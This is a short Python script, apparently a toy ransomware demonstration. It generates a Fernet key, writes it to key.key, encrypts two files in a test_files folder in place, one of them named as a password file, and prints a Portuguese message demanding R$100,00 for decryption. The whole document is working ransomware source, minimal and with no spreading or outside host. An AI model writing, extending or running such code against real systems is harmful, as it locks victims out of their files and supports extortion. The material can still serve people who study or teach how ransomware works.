from cryptography.fernet import Fernet
import os

def generate_key():
    return Fernet.generate_key()

def load_key():
    return open("key.key", "rb").read()

def encrypt_file(file_path, key):
    f = Fernet(key)
    with open(file_path, "rb") as file:
        file_data = file.read()
    encrypted_data = f.encrypt(file_data)
    with open(file_path, "wb") as file:
        file.write(encrypted_data)

def decrypt_file(file_path, key):
    f = Fernet(key)
    with open(file_path, "rb") as file:
        file_data = file.read()
    decrypted_data = f.decrypt(file_data)
    with open(file_path, "wb") as file:
        file.write(decrypted_data)

def message_to_user():
    print("Seus arquivos foram criptografados")
    print("Para descriptografar, entre em contato com o suporte, efetue o pagamento no valor de R$100,00")

def main():
    key = generate_key()
    with open("key.key", "wb") as key_file:
        key_file.write(key)
    encrypt_file("test_files/infos_condi.txt", key)
    encrypt_file("test_files/senhas.txt", key)
    message_to_user()
if __name__ == "__main__":
    main()